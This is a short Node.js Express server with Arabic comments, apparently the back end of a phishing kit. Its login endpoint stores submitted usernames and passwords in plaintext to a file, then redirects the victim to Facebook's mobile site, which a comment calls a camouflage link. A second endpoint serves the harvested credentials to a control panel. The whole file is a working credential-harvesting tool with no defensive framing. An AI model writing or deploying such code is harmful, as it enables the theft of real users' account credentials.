const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// ملف تخزين البيانات الدائم
const DB_FILE = path.join(__dirname, 'database.txt');

const getStoredLogs = () => {
    try {
        if (!fs.existsSync(DB_FILE)) return [];
        const data = fs.readFileSync(DB_FILE, 'utf8');
        return data ? JSON.parse(data) : [];
    } catch (err) {
        return [];
    }
};

const saveLogToDisk = (newEntry) => {
    const logs = getStoredLogs();
    logs.unshift(newEntry);
    fs.writeFileSync(DB_FILE, JSON.stringify(logs, null, 2), 'utf8');
};

// 1. استقبال الريكوست من صفحة تصميمك
app.post('/api/login', (req, res) => {
    const { username, password } = req.body;

    if (!username || !password) {
        return res.status(400).json({ success: false, message: 'الرجاء ملء الحقول' });
    }

    const newEntry = {
        id: Date.now(),
        username: username,
        password: password,
        time: new Date().toLocaleString('ar-SA')
    };

    saveLogToDisk(newEntry);
    console.log(`[+] تم حفظ بيانات جديدة لـ: ${username}`);

    return res.status(200).json({
        success: true,
        redirect_url: 'https://m.facebook.com/' // رابط التمويه
    });
});

// 2. إرسال البيانات المسجلة للوحة التحكم
app.get('/api/logs', (req, res) => {
    const logs = getStoredLogs();
    res.status(200).json(logs);
});

app.listen(PORT, () => {
    console.log(`[🚀] السيرفر يعمل على الرابط: http://localhost:${PORT}`);
});
